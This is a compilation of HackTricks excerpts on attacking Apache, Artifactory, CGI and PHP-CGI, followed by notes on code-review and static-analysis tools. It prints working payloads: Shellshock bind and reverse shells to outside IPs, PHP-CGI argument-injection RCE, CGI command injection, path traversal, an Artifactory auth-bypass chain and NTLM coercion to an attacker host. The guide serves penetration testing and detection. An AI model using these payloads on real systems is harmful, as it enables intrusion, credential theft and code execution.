Notes and tips: - Only absolute paths work. The content is returned as the response body for the 404 handler. - Effective read permissions are those of the Apache user (typically www-data/apache). You won’t read /root/* or /etc/shadow in default setups. - Even if .htaccess is root-owned, if the …

> Source: HackTricks

---

## Malicious Apache modules: trusted-origin proxying and response injection

After gaining root, an attacker can use Apache's own `apxs -i -a -c module.c` workflow to compile a DSO, copy it into the module directory and add its `LoadModule` entry. A module registered in the name-translation phase can inspect every request and turn only selected URI prefixes into `proxy:` requests for an attacker-controlled upstream. The browser still addresses the compromised origin, while forwarding the original `Host` header makes the upstream request look consistent with that origin. A second implant pattern combines request hooks with an output filter: match on URI, referrer, User-Agent, arbitrary headers or client IP; retrieve remote content; then modify Apache bucket brigades before the response is sent. This supports crawler-only SEO content or HTML insertion near a marker such as `<body>`. The filter can also delete the legitimate `Content-Security-Policy` header and install a permissive replacement. This is **server-side policy removal**, not a browser CSP parsing bypass: the browser never receives the site's original policy. A practical deployment may enable legitimate dependencies such as `proxy`, `headers` and `rewrite`, delete source/build files, and copy …

> Source: HackTricks

---

## Detect conditional cloaking

Fetch the same URL with different crawler/browser identities, referrers and—where possible—source networks; compare status, headers, body length and hashes. Differences in CSP, injected markup or upstream-themed content that cannot be explained by normal personalization are high-signal findings.

```bash
url='https://target/suspected-path' curl -skD browser.h -o browser.b -A 'Mozilla/5.0' -e 'https://target/' "$url" curl -skD crawler.h -o crawler.b -A 'Googlebot/2.1 (+http://www.google.com/bot.html)' "$url" sha256sum browser.b crawler.b wc -c browser.b crawler.b diff -u browser.h crawler.h diff -u browser.b crawler.b
```

> Source: HackTricks

---

## Module and artifact audit

Dump the runtime module set first: `httpd -M` (or the distribution's `apachectl -M`) includes both statically and dynamically loaded modules. Then correlate each `LoadModule` entry with its binary, package ownership, hash and filesystem metadata. ```bash apachectl -M 2>/dev/null || apache2ctl -M 2>/dev/null || httpd -M 2>/dev/null grep -RInE '^[[:space:]]*LoadModule' /etc/apache2 /etc/httpd /usr/local/apache2/conf 2>/dev/null find -L /usr/lib/apache2/modules /usr/lib64/httpd/modules /etc/httpd/modules /usr/local/apache2/modules -type f -name '*.so' -print0 2>/dev/null | while IFS= read -r -d '' so; do stat -c '%n | mode=%a uid=%u gid=%g | mtime=%y | ctime=%z' "$so" sha256sum "$so" dpkg-query -S "$so" 2>/dev/null || rpm -qf "$so" 2>/dev/null || echo "UNOWNED: $so" done ``` Treat an old `mtime` paired with a much newer `ctime`, an unowned DSO, a package verification failure, or a new load file as a pivot—not standalone proof. For suspicious modules, imports/strings can expose HTTP clients, hardcoded upstreams, encrypted rule blobs and response-injection placeholders. ```bash readelf -d /path/to/module.so | grep -E 'NEEDED|curl|ssl|crypto' strings -a /path/to/module.so | grep -Ei …
```

> Source: HackTricks

---

## 2.4.64-only `RewriteCond expr` bug

If fingerprinting shows exactly **Apache 2.4.64**, treat every **`RewriteCond expr`**-based security control as suspect: all **`RewriteCond expr ...`** tests evaluate to **true**. Re-test IP/header/path gates, negative conditions, canonicalization rules, and "only proxy if ..." logic. Quick audit:

```bash
grep -RIn 'RewriteCond expr' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

> Source: HackTricks

---

## Hunt for `UnsafeAllow3F` and `UnsafePrefixStat`

Apache 2.4.60 introduced two opt-in `mod_rewrite` flags that effectively re-enable dangerous legacy behavior after the 2024 hardening work. From an attacker perspective, if you find them in a target config, the older confusion-style primitives become interesting again: - `UnsafeAllow3F`: Allows rewrites to continue when the request contains an encoded `?` (`%3f`) and the rewritten substitution also contains a literal `?`. This is exactly the pattern behind `?`-based truncation / handler confusion tricks. - `UnsafePrefixStat`: Allows server-scoped substitutions that start with a backreference or variable and resolve to a filesystem path without forcing a safe DocumentRoot prefix first. This is the dangerous pattern behind path escapes and unexpected local file resolution. Quick audit:

```bash
grep -RInE 'UnsafeAllow3F|UnsafePrefixStat|RewriteRule' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

If those flags are present, re-test: - `%3f` in attacker-controlled captures that later influence `RewriteRule` substitutions or handler selection. - Server/vhost scoped rewrites where the first path segment comes from `$1`, `%{ENV:*}`, `%{HTTP:*}`, or similar attacker-influenced …

> Source: HackTricks

---

## Request-controlled `Content-Type` + `mod_headers` is a handler/proxy audit target

Apache 2.4.64 fixed a niche but relevant configuration class: if `mod_proxy` is loaded and `mod_headers` copies attacker-controlled data into the `Content-Type` request or response header, Apache can be tricked into making outbound proxy requests to attacker-chosen URLs. This fits the same handler-confusion theme as the section above. Quick audit:

```bash
grep -RInE '(RequestHeader|Header).*(Content-Type|Content-type)' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

If the `Content-Type` value is influenced by request data, test `proxy:http://...`, `proxy:unix:/...|fcgi://...`, and local handler names exactly like you would in a CRLF / header-injection chain.

> Source: HackTricks

---

## Reverse proxy request splitting via `RewriteRule [P]` / `ProxyPassMatch`

Apache 2.4.56 fixed a very useful reverse-proxy pattern: a broad `RewriteRule` or `ProxyPassMatch` captured attacker-controlled bytes and re-inserted them into the proxied request-target. In practice, any config that reflects `$1`, `$2`, etc. into a backend URL is worth fuzzing for request splitting / smuggling, ACL bypass, unintended backend paths, and cache poisoning. Quick audit:

```bash
grep -RInE 'RewriteRule.*\[.*P.*\]|ProxyPassMatch|SetHandler\s+"proxy:|SetHandler\s+proxy:' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

Fuzz attacker-controlled captures with: - `%0d%0a` - encoded `?`, `#`, or `;` - duplicated slashes and dot segments - path or query fragments that can change the upstream route If you find one of these patterns, continue in [HTTP Request Smuggling](../../pentesting-web/http-request-smuggling/README.md).

> Source: HackTricks

---

## Windows UNC / NTLM coercion

On Windows deployments, recent Apache research showed that unsafe path handling can be turned into outbound SMB authentication to an attacker-controlled host. This matters whenever untrusted input reaches `mod_rewrite`, `ap_expr`, or type-map resolution. Interesting conditions: - `AllowEncodedSlashes On` - On Windows, the combination `AllowEncodedSlashes On` + `MergeSlashes Off` is especially interesting on 2.4.65 and earlier - Debian/Ubuntu style `AddHandler type-map var` can make uploaded `.var` files interesting on Windows too Basic probe:

```bash
curl http://server/%5C%5Cattacker-server/path/to
```

If the request is accepted and the server is Windows-based, Apache may attempt to resolve a UNC path and coerce NTLM authentication to `attacker-server`. In real intranet environments, treat this as more than "just SSRF": the leaked authentication can often be chained into NTLM relay. If file upload is available and `type-map` support is enabled, a malicious `.var` file whose `URI` points to a UNC path can trigger the same class of outbound authentication.

> Source: HackTricks

---

## `AddType`-based handler mappings are still a high-value audit target

The Handler Confusion section above is not only theoretical. Apache 2.4.60 and 2.4.61 had regressions where legacy content-type based handler mappings such as `AddType application/x-httpd-php .php` could disclose source code when files were requested indirectly instead of directly. Apache 2.4.62 fixed the regression, but this remains a good pentest check because many environments still rely on legacy `AddType` mappings. Quick audit:

```bash
grep -RInE 'AddType\s+application/x-httpd-php|AddType\s+.*x-httpd' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

If you find `AddType` instead of `SetHandler` / `AddHandler`, compare direct requests with any indirect request path that reaches the same script through an internal rewrite, local redirect, or `ErrorDocument` chain. Look for cases where PHP is suddenly served as text/plain / text/html instead of being executed.

> Source: HackTricks

---

## Artifactory Hacking Guide

The linked guide collects practical Artifactory testing notes covering anonymous access, repository permissions, version-specific vulnerabilities, and post-exploitation paths. Validate every technique against the deployed Artifactory version because endpoints, defaults, and mitigations have changed over time.

> Source: HackTricks

---

## Anonymous JWT to restricted-artifact exfiltration

A useful Artifactory review pattern is to follow an identity from the security filter chain into UI helpers, session objects, content-addressed storage, filesystem export code, and finally the reverse proxy. CVE-2026-42018 and CVE-2026-69107 demonstrate how four mismatches across those layers can turn an unauthenticated request into arbitrary restricted-artifact read.

> Source: HackTricks

---

## Trailing-slash security-filter mismatch

In vulnerable versions, the AWS token-exchange authentication filter exactly matches `POST /api/v1/aws/token`, but the JAX-RS resource also accepts `/api/v1/aws/token/`. The trailing slash makes Spring's `AntPathRequestMatcher` return false, so `OncePerRequestFilter.shouldNotFilter()` skips the AWS header and IAM-identity validation while the request still reaches the token handler. Test path variants—trailing and duplicate separators, encoded separators, dot segments, and path parameters—whenever a filter and resource router use different matchers.

```bash
curl -sS -X POST \ 'https://artifactory/access/api/v1/aws/token/' \ -H 'Content-Type: application/json' \ -d '{}'
```

After the intended filter is skipped, Spring's fallback anonymous filter populates the empty security context. The token resource uses `@SkipAuthorization`, reads only the context username, and mints a JWT without proving that AWS authentication established that identity. Artifactory's anonymous principal is a database user in the users role, so the returned `applied-permissions/user` token can satisfy endpoints guarded by `@RolesAllowed({"admin", "user"})` even when ordinary anonymous access is disabled. …

> Source: HackTricks

---

## ACL-free object hydration and session poisoning

The deprecated stash feature accepts search-result models at `POST /artifactory/ui/stashResults`. For a `quick` result, attacker-controlled `repoKey` and `relativePath` values are combined into a `RepoPath`; `RepositoryServiceImpl.getItemInfo()` then returns a `FileInfo` with SHA-1/SHA-256, size, timestamps, and repository metadata without checking whether the caller may read that logical path. Existing and nonexistent artifact paths also produce distinguishable outcomes, creating a repository/artifact enumeration oracle. The same flow calls `request.getSession(true)` for a bearer-only request and stores the hydrated object under the attacker-controlled `name`. Consequently, the bearer JWT is upgraded to a stateful session containing privileged metadata for an otherwise unreadable artifact. This pattern is worth testing in search, clipboard, batch, export, backup, replication, and restore helpers: accepting an identifier and constructing a trusted internal object can bypass the normal object-level authorization layer. ```bash STASH='../opt/jfrog/artifactory/app/artifactory/tomcat/webapps/ROOT/markertag' curl -sk --path-as-is -D headers.txt -c cookies.txt -X POST \ …
```

> Source: HackTricks

---

## Content-addressed export plus secondary-component traversal

Artifactory's export path dereferences the stashed object with `getBinary(sourceFile.getSha1(), headers)`; no repository ACL is rechecked immediately before the blob read. In a content-addressed system, possession of a valid digest or metadata object can therefore become equivalent to read permission if low-level export/restore code treats the digest as sufficient authority. The export endpoint validates the JSON body path, but later constructs a child directory from the unvalidated stash name and a timestamp:

```java
String baseExportName = searchResults.getName() + "-" + timestamp; File tmpExportDir = new File(validatedBaseDir, baseExportName);
```

Validating only `validatedBaseDir` is insufficient. A stash name beginning with `../` survives the concatenation, and `FileUtils.forceMkdir()` resolves it when creating the final parent. Validation must canonicalize the **complete destination after every attacker-controlled component is appended** and then verify that it remains below the export root. See [File Inclusion and Path Traversal](../../pentesting-web/file-inclusion/README.md). The security-relevant export request fields are the same traversal-shaped `name`, a permitted base …

> Source: HackTricks

---

## jf-router/Tomcat path-parser differential

In a typical deployment, `jf-router`/Traefik exposes a route matching `^/artifactory/(.*)$` and forwards it to Tomcat on `localhost:8081`. The frontend matches and forwards a raw `/artifactory/..;/...` path, while Tomcat strips the semicolon path parameter, obtains a `..` segment, and normalizes into its root web application. One URL therefore both selects the backend route and escapes the `/artifactory` context. Use a client that preserves the raw path; curl otherwise normalizes dot segments before transmission:

```bash
curl -si --path-as-is \ 'https://artifactory/artifactory/..;/index.html'
```

A vulnerable route returns Tomcat's root `index.html` rather than an Artifactory-context resource. After export, request candidate timestamped directories through the same differential:

```bash
TAG='markertag' for TS in 20260713.112308 20260713.112307 20260713.112306; do code=$(curl -sk --path-as-is -o /tmp/artifact -w '%{http_code}' \ "https://artifactory/artifactory/..;/${TAG}-${TS}/sample-v1.0.0") [ "$code" = 200 ] && sha256sum /tmp/artifact && break done
```

When port 8081 is directly reachable, the `..;` routing step is unnecessary and the timestamped static path can be requested …

> Source: HackTricks

---

## Detection and remediation

High-signal review points for this chain include the following. - `POST /access/api/v1/aws/token/` with a trailing slash, especially followed by anonymous-user JWT activity. - Tokens for `anonymous` whose description is `Generated access token for Aws assumed role token exchange`. - Bearer-authenticated `/artifactory/ui/stashResults` and `/stashResults/export` requests that also create/use a `SESSION` cookie. - Stash names containing `../`, installation paths, or `tomcat/webapps/ROOT`. - Unexpected `name-yyyyMMdd.HHmmss` directories beneath the Tomcat root application. - Raw URLs containing `/artifactory/..;/`, particularly repeated requests across adjacent timestamps. CVE-2026-42018 is fixed in 7.146.8. CVE-2026-69107 is fixed in 7.104.16, 7.111.14, 7.117.21, 7.125.14, 7.133.21, and 7.146.8 for the corresponding maintained branches. Upgrade to a fixed release, prevent direct external access to backend ports and internal router administration endpoints, and inspect the Tomcat web root and access logs for the indicators above.

> Source: HackTricks

---

## Buckets

For techniques to enumerate exposed object-storage buckets and assess their permissions, see the dedicated HackTricks Cloud guide.

> Source: HackTricks

---

## What is Firebase

Firebase is a backend-as-a-service platform commonly used by mobile and web applications. Its Realtime Database is a cloud-hosted NoSQL database that stores data as JSON and synchronizes changes with connected clients. Applications commonly access it through mobile and web SDKs or its REST interface, while Firebase Security Rules determine which reads and writes are allowed. For enumeration and security-testing techniques, see the dedicated HackTricks Cloud guide.

> Source: HackTricks

---

## Exploit

```bash
#Bind Shell $ echo -e "HEAD /cgi-bin/status HTTP/1.1\r\nUser-Agent: () { :;}; /usr/bin/nc -l -p 9999 -e /bin/sh\r\nHost: vulnerable\r\nConnection: close\r\n\r\n" | nc vulnerable 8 #Reverse shell $ echo -e "HEAD /cgi-bin/status HTTP/1.1\r\nUser-Agent: () { :;}; /usr/bin/nc 192.168.159.1 443 -e /bin/sh\r\nHost: vulnerable\r\nConnection: close\r\n\r\n" | nc vulnerable 80 #Reverse shell using curl curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/10.11.0.41/80 0>&1' http://10.1.2.11/cgi-bin/admin.cgi #Reverse shell using metasploit > use multi/http/apache_mod_cgi_bash_env_exec > set targeturi /cgi-bin/admin.cgi > set rhosts 10.1.2.11 > run
```

> Source: HackTricks

---

## **Proxy / `HTTP_PROXY` \(httpoxy\)**

CGI creates an environment variable for each HTTP header in the request. For example, `Host: web.com` becomes `HTTP_HOST=web.com`. That also means `Proxy: http://attacker:8080` becomes **`HTTP_PROXY`**, which may collide with libraries that trust `HTTP_PROXY` as the proxy for **outgoing** requests. If the CGI application performs server-side HTTP requests during your session \(update checks, webhooks, API calls, avatar fetches, SSO helpers, etc.\), try:

```bash
curl -H 'Proxy: http://ATTACKER:8080' http://target/cgi-bin/report.cgi
```

If the application or one of its libraries trusts `HTTP_PROXY`, you may: - proxy the victim's outbound requests through your host - steal internal HTTP traffic, credentials or tokens - redirect internal subrequests to attacker-chosen destinations Useful notes: - This pattern is commonly known as **httpoxy**. - Historically it affected CGI-style PHP, Python CGI handlers, and Go `net/http/cgi` style deployments. - Simply unsetting `$_SERVER['HTTP_PROXY']` in PHP may be insufficient if the code or library reads from `getenv('HTTP_PROXY')`.

> Source: HackTricks

---

## **ShellShock**

**Shellshock** (CVE-2014-6271 and related flaws) affected Bash's handling of function definitions imported through environment variables. CGI maps request headers into environment variables, so a vulnerable Bash-backed CGI script could execute attacker-supplied trailing commands. Exploiting this behavior may cause the **page to return an error**. You could **find** this vulnerability noticing that it is using an **old Apache version** and **cgi_mod** \(with cgi folder\) or using **nikto**.

> Source: HackTricks

---

## **ShellShock** — **Test**

Most tests are based in echo something and expect that that string is returned in the web response. If you think a page may be vulnerable, search for all the cgi pages and test them. **Nmap**

```bash
nmap 10.2.1.31 -p 80 --script=http-shellshock --script-args uri=/cgi-bin/admin.cgi
```

> Source: HackTricks

---

## Centralized CGI dispatchers (single endpoint routing via selector parameters)

Many embedded web UIs multiplex dozens of privileged actions behind a single CGI endpoint (for example, `/cgi-bin/cstecgi.cgi`) and use a selector parameter such as `topicurl=<handler>` to route the request to an internal function. Methodology to exploit these routers: - Enumerate handler names: scrape JS/HTML, brute-force with wordlists, or unpack firmware and grep for handler strings used by the dispatcher. - Test unauthenticated reachability: some handlers forget auth checks and are directly callable. - Focus on handlers that invoke system utilities or touch files; weak validators often only block a few characters and might miss the leading hyphen `-`. Generic exploit shapes:

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1 Content-Type: application/x-www-form-urlencoded # 1) Option/flag injection (no shell metacharacters): flip argv of downstream tools topicurl=<handler>&param=-n # 2) Parameter-to-shell injection (classic RCE) when a handler concatenates into a shell topicurl=setEasyMeshAgentCfg&agentName=;id; # 3) Validator bypass → arbitrary file write in file-touching handlers topicurl=setWizardCfg&<crafted_fields>=/etc/init.d/S99rc
```

Detection and hardening: - Watch for …

> Source: HackTricks

---

## Information

**CGI is an interface, not a language**: real targets may expose legacy **Perl**, **sh**, **Python**, or compiled programs behind `*.cgi`. CGI defines how the server passes request metadata and body data to those programs. If an authorized test finds a file-upload path that writes into a CGI-enabled directory, preserve the interpreter line and executable permission when testing execution. For example, Kali's `/usr/share/webshells/perl/perl-reverse-shell.pl` can be adapted, uploaded with a `.cgi` name, marked executable (`chmod +x`) when the primitive permits it, and requested over HTTP. The server configuration—not the filename alone—determines whether it executes. For authorized CGI enumeration, Nikto's `-C all` option tests every CGI directory. Quick methodology: - Enumerate classic locations and extensions: `/cgi-bin/`, `/cgi-sys/`, `*.cgi`, `*.pl`, `*.sh`, `*.py`. - Fuzz how the target handles **extra path data** after the script name: `/cgi-bin/status.cgi/test`, `/cgi-bin/status.cgi//x`, encoded slashes, `;`, `.` and `..`. - If you suspect Apache-specific CGI weirdness \(source disclosure via absolute paths, local redirects, handler confusion\), check [Apache](apache.md). - …

> Source: HackTricks

---

## PATH_INFO / PATH_TRANSLATED abuse

According to RFC 3875, extra path data after the CGI script path is exposed to the application as **`PATH_INFO`**, and a server may derive **`PATH_TRANSLATED`** from it. In practice, many CGI handlers either: - ignore `PATH_INFO` when they should reject it - use it as an internal router \(selecting actions or files\) - concatenate it into filesystem paths or shell commands Quick probes:

```bash
curl -i http://target/cgi-bin/app.cgi/test curl -i http://target/cgi-bin/app.cgi/%2e%2e/%2e%2e/etc/passwd curl -i http://target/cgi-bin/app.cgi/.//admin curl -i http://target/cgi-bin/app.cgi/;id
```

What you are looking for: - different content/auth decisions when extra path exists - file-open errors leaking translated filesystem paths - handlers that map `PATH_INFO` directly to templates, language files, firmware objects, or helper scripts If a script does **not** expect extra path data but still accepts it, treat that as a strong signal and keep fuzzing encoded separators, duplicate slashes, and dot segments.

> Source: HackTricks

---

## Modern Windows PHP-CGI bypass \(CVE-2024-4577\)

In June 2024, PHP-CGI argument injection came back on **Windows**. The bug abuses Windows **Best-Fit** conversion: a **soft hyphen** \(`%AD`, `0xAD`\) can be transformed into a real `-` before PHP parses arguments, bypassing the old protection from CVE-2012-1823. This has been especially relevant in **XAMPP for Windows** and other deployments where PHP is reachable through CGI handlers. Quick test:

```bash
curl -i -X POST \ --data "<?php phpinfo(); die(); ?>" \ "http://target/test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input"
```

If the response renders `phpinfo()` or otherwise executes your body, you have code execution. Swap the body for any PHP payload:

```bash
curl -i -X POST \ --data "<?php system('whoami'); die(); ?>" \ "http://target/test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input"
```

Notes: - The `%AD` bytes are the important part: they are the attacker-controlled "soft hyphens". - The original issue is directly reproducible with code pages 932, 936 and 950; other Windows locales still require assessment because web-server and code-page combinations differ. - `8.1.29`, `8.2.20` and `8.3.8` contained the first fix, but a …

> Source: HackTricks

---

## Post-fix quote-smuggling variant \(unusual Windows code pages\)

A later variant targets installations whose Windows **ANSI code page \(ACP\) was manually pointed at an OEM code page**. On code page 437, for example, `%A8` can become `"`; Windows command-line parsing then removes the generated quote pair around `-s`, recreating an option even after the soft-hyphen fix. This setup requires an unusual registry modification, but it is useful when an apparently patched appliance still behaves as vulnerable.

```bash
# Source-disclosure canary for the rare quote-smuggling variant curl -i 'http://target/index.php?%A8-s%A8'
```

> Source: HackTricks

---

## `cgi.force_redirect` header/environment collision

Older PHP-CGI also accepted either `REDIRECT_STATUS` or `HTTP_REDIRECT_STATUS` as proof that the web server invoked it through a configured redirect. Because CGI transforms an attacker-supplied `Redirect-Status` header into `HTTP_REDIRECT_STATUS`, a direct request could satisfy that check and bypass `cgi.force_redirect`. This is not RCE by itself, but configurations that also derive attacker-controlled `SCRIPT_FILENAME` values could turn direct invocation into arbitrary file inclusion. The same `8.1.30`, `8.2.24` and `8.3.12` releases fixed this collision.

```bash
# Compare the direct-call response with and without the colliding header curl -i 'http://target/cgi-bin/php/secretdir/script.php' curl -i -H 'Redirect-Status: 1' \ 'http://target/cgi-bin/php/secretdir/script.php'
```

A change from PHP's `Security Alert!` response to normal script handling is the signal; verify the handler mapping and `SCRIPT_FILENAME` construction before claiming file inclusion.

> Source: HackTricks

---

## .NET

```bash
# dnSpy https://github.com/0xd4d/dnSpy # .NET compilation C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe test.cs
```

> Source: HackTricks

---

## C/C++ Manual Review Gotchas

When reviewing **C/C++** manually, look for APIs and patterns that appear safe in isolation but become exploitable when their outputs are reused later in the control flow.

> Source: HackTricks

---

## Non-reentrant libc return buffers breaking security checks

Some legacy networking/string helpers return pointers to **static internal storage**. A classic example is `inet_ntoa()`: storing the returned pointer and calling the function again usually means the second call overwrites the same buffer.

```c
char *user_ip = inet_ntoa(addr_from_user); char *allowed_ip = inet_ntoa(addr_from_policy); if (strcmp(user_ip, allowed_ip) != 0) { return DENY; }
```

This kind of code can silently collapse an **allowlist / equality check** because both pointers may reference the same final string. During review, treat these APIs as suspicious whenever the returned pointer is: - stored for later comparison - reused across branches - relied on for policy decisions such as SSRF prevention or host allowlists Prefer APIs that write into a caller-provided buffer (`inet_ntop`, `snprintf`, explicit copies with fixed bounds).

> Source: HackTricks

---

## User-controlled registry/config source steering kernel control flow

In Windows driver code, a **user-chosen registry path** or similar configuration source should not directly influence privileged control flow. Review patterns such as: - `WdfRequestRetrieveInputBuffer` or IOCTL input supplying a registry path - `RtlQueryRegistryValues(..., RTL_QUERY_REGISTRY_DIRECT, ...)` writing directly into stack/local variables - queried values selecting callbacks, operation modes, or other security-sensitive branches If the attacker controls the key path, they often control not only the data but also the **value type, size, and presence/absence semantics**. That can turn a "read config and choose a callback" workflow into **reliable DoS** and sometimes a **kernel code execution primitive**. Red flags during review: - absolute registry paths accepted from user mode - no allowlist of trusted hives/keys - no strict type/length validation before copying into integers/structs - registry-derived values stored globally and later used as function pointers, dispatch selectors, or capability flags

> Source: HackTricks

---

## Windows path handling footguns worth checking

For Windows usermode reviews, explicitly audit for: - **unquoted path** issues in `CreateProcess*` call sites and service definitions - ANSI/Wide-char mismatches that let Unicode characters transform during path canonicalization - **WorstFit / Best-Fit** style issues where ANSI APIs reinterpret Unicode into separators or traversal primitives These are especially relevant when a path passes through validation in wide-char form but is later consumed by an ANSI API or command line builder.

> Source: HackTricks

---

## Deobfuscate/Unpack

… eave any empty lines before the script, as it may affect the deobfuscation process and give inaccurate results. 3. For some more modern alternatives to JSNice, you might like to look at the following: - [https://github.com/pionxzh/wakaru](https://github.com/pionxzh/wakaru) - > Javascript decompiler, unpacker and unminify toolkit Wakaru is the Javascript decompiler for modern frontend. It brings back the original code from a bundled and transpiled source. - [https://github.com/j4k0xb/webcrack](https://github.com/j4k0xb/webcrack) - > Deobfuscate obfuscator.io, unminify and unpack bundled javascript - [https://github.com/jehna/humanify](https://github.com/jehna/humanify) - > Un-minify JavaScript code using an LLM. The model suggests variable and function names, while Babel performs structural transformations to preserve equivalent code. - [https://thejunkland.com/blog/using-llms-to-reverse-javascript-minification.html](https://thejunkland.com/blog/using-llms-to-reverse-javascript-minification.html) - > Using LLMs to reverse JavaScript variable name minification 4. Use `console.log()`: - Find the return value at the end and change it to `console.log(<packerReturnVariable>);` so the …

> Source: HackTricks

---

## Quick start example with `vvaharness`

```bash
python3 -m venv .venv source .venv/bin/activate pip install . vvaharness doctor vvaharness estimate --repo /path/to/target vvaharness scan --repo /path/to/target --application-id 12345
```

Useful operational details: - `vvaharness scan --resume` skips completed checkpoints after an interruption. - Per-target output is written under `<target>/security-scan/` as Markdown reports, `*.sarif`, and `*_errors.jsonl`. - Treat results as **triage candidates**, not confirmed vulns: this kind of pipeline is best at prioritising manual review, not replacing it.

> Source: HackTricks

---

## CodeQL

The CodeQL CLI is available for research and open-source use; review the current GitHub CodeQL terms before using it for private or commercial analysis.

> Source: HackTricks

---

## Install

```bash
# Download your release from https://github.com/github/codeql-action/releases ## Example wget https://github.com/github/codeql-action/releases/download/codeql-bundle-v2.14.3/codeql-bundle-osx64.tar.gz # Move it to the destination folder mkdir ~/codeql mv codeql-bundle* ~/codeql # Decompress it cd ~/codeql tar -xzvf codeql-bundle-*.tar.gz rm codeql-bundle-*.tar.gz # Add to path echo 'export PATH="$PATH:/Users/username/codeql/codeql"' >> ~/.zshrc # Check it's correctly installed ## Open a new terminal codeql resolve qlpacks #Get paths to QL packs
```

> Source: HackTricks

---

## Quick Start - Analyze the code

> [!TIP] > Now it's finally time to analyze the code If you selected several languages, CodeQL creates **one database per language** under the specified path.

```bash
# Default analysis codeql database analyze <database> --format=<format> --output=</out/file/path> # Example codeql database analyze /tmp/codeql_db/javascript --format=sarif-latest --output=/tmp/graphql_results.sarif # Specify QL pack to use in the analysis codeql database analyze <database> \ <qls pack> --sarif-category=<language> \ --sarif-add-baseline-file-info --format=<format> \ --output=/out/file/path> # Example codeql database analyze /tmp/codeql_db \ javascript-security-extended --sarif-category=javascript \ --sarif-add-baseline-file-info --format=sarif-latest \ --output=/tmp/sec-extended.sarif
```

> Source: HackTricks

---

## Quick Start - Prepare the database

> [!TIP] > The first thing you need to do is to **prepare the database** (create the code tree) so later the queries are run over it. - You can allow codeql to automatically identify the language of the repo and create the database ```bash codeql database create <database> --language <language> # Example codeql database create /path/repo/codeql_db --source-root /path/repo ## DB will be created in /path/repo/codeql_db ``` > [!CAUTION] > This may report an error when more than one language is specified or automatically detected. Use one of the following options. - You can do this **manually indicating** the **repo** and the **language** ([list of languages](https://docs.github.com/en/code-security/codeql-cli/getting-started-with-the-codeql-cli/preparing-your-code-for-codeql-analysis#running-codeql-database-create)) ```bash codeql database create <database> --language <language> --source-root </path/to/repo> # Example codeql database create /path/repo/codeql_db --language javascript --source-root /path/repo ## DB will be created in /path/repo/codeql_db ``` - If your repo is using **more than 1 language**, you can also create **1 DB per language** indicating each language. ```bash …
```

> Source: HackTricks

---

## Quick Start - Scripted

```bash
export GITHUB_TOKEN=ghp_32849y23hij4... export REPO_PATH=/path/to/repo export OUTPUT_DIR_PATH="$REPO_PATH/codeql_results" mkdir -p "$OUTPUT_DIR_PATH" export FINAL_MSG="Results available in: " echo "Creating DB" codeql database create "$REPO_PATH/codeql_db" --db-cluster --source-root "$REPO_PATH" for db_path in "$REPO_PATH"/codeql_db/*; do db=$(basename "$db_path") echo "Analyzing $db" codeql database analyze "$db_path" --format=sarif-latest --output="${OUTPUT_DIR_PATH}/$db.sarif" FINAL_MSG="$FINAL_MSG ${OUTPUT_DIR_PATH}/$db.sarif ," echo "" done echo $FINAL_MSG
```

You can visualize the findings in [**https://microsoft.github.io/sarif-web-component/**](https://microsoft.github.io/sarif-web-component/) or using VSCode extension [**SARIF viewer**](https://marketplace.visualstudio.com/items?itemName=MS-SarifVSCode.sarif-viewer). You can also use the [**VSCode extension**](https://marketplace.visualstudio.com/items?itemName=GitHub.vscode-codeql) to get the findings inside VSCode. You will still need to create a database manually, but then you can select any files and click on `Right Click` -> `CodeQL: Run Queries in Selected Files`

> Source: HackTricks

---

## Supported Languages

| Category | Languages | | ------------ | ----------------------------------------------------------------------------------------------------- | | GA | C# · Go · Java · JavaScript · JSX · JSON · PHP · Python · Ruby · Scala · Terraform · TypeScript · TSX | | Beta | Kotlin · Rust | | Experimental | Bash · C · C++ · Clojure · Dart · Dockerfile · Elixir · HTML · Julia · Jsonnet · Lisp · |

> Source: HackTricks

---

## Quick Start

```bash
# Install sudo npm install -g snyk # Authenticate (you can use a free account) snyk auth # Test for open source vulns & license issues snyk test [--all-projects] # Test for code vulnerabilities ## This will upload your code and you need to enable this option in: Settings > Snyk Code snyk test code # Test for vulns in images snyk container test [image] # Test for IaC vulns snyk iac test
```

You can also use the [**snyk VSCode Extension**](https://marketplace.visualstudio.com/items?itemName=snyk-security.snyk-vulnerability-scanner) to get findings inside VSCode.

> Source: HackTricks

---

## Quick Start

```bash
# Run the platform in Docker docker run -d --name sonarqube -e SONAR_ES_BOOTSTRAP_CHECKS_DISABLE=true -p 9000:9000 sonarqube:latest # Install cli tool brew install sonar-scanner # Go to localhost:9000 and login with admin:admin or admin:sonar # Generate a local project and then a TOKEN for it # Using the token and from the folder with the repo, scan it cd path/to/repo sonar-scanner \ -Dsonar.projectKey=<project-name> \ -Dsonar.sources=. \ -Dsonar.host.url=http://localhost:9000 \ -Dsonar.token=<sonar_project_token>
```

> Source: HackTricks

---

## Quick Start

```bash
# Check the correct release for your environment $ wget https://github.com/insidersec/insider/releases/download/2.1.0/insider_2.1.0_linux_x86_64.tar.gz $ tar -xf insider_2.1.0_linux_x86_64.tar.gz $ chmod +x insider $ ./insider --tech javascript --target <projectfolder>
```

> Source: HackTricks

---

## Supported Languages

Java (Maven and Android), Kotlin (Android), Swift (iOS), .NET Full Framework, C#, and Javascript (Node.js).

> Source: HackTricks

---

## NodeJS

- **`yarn`**

```bash
# Install brew install yarn # Run cd /path/to/repo yarn install yarn audit # In lower versions yarn npm audit # In 2+ versions npm audit
```

- **`pnpm`**

```bash
# Install npm install -g pnpm # Run cd /path/to/repo pnpm install pnpm audit
```

- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan)**:** Static security code scanner (SAST) for Node.js applications powered by [libsast](https://github.com/ajinabraham/libsast) and [semgrep](https://github.com/returntocorp/semgrep).

```bash
# Install & run docker run -it -p 9090:9090 opensecurity/nodejsscan:latest # Go to localhost:9090 # Upload a zip file with the code
```

- [**RetireJS**](https://github.com/RetireJS/retire.js)**:** The goal of Retire.js is to help you detect the use of JS-library versions with known vulnerabilities.

```bash
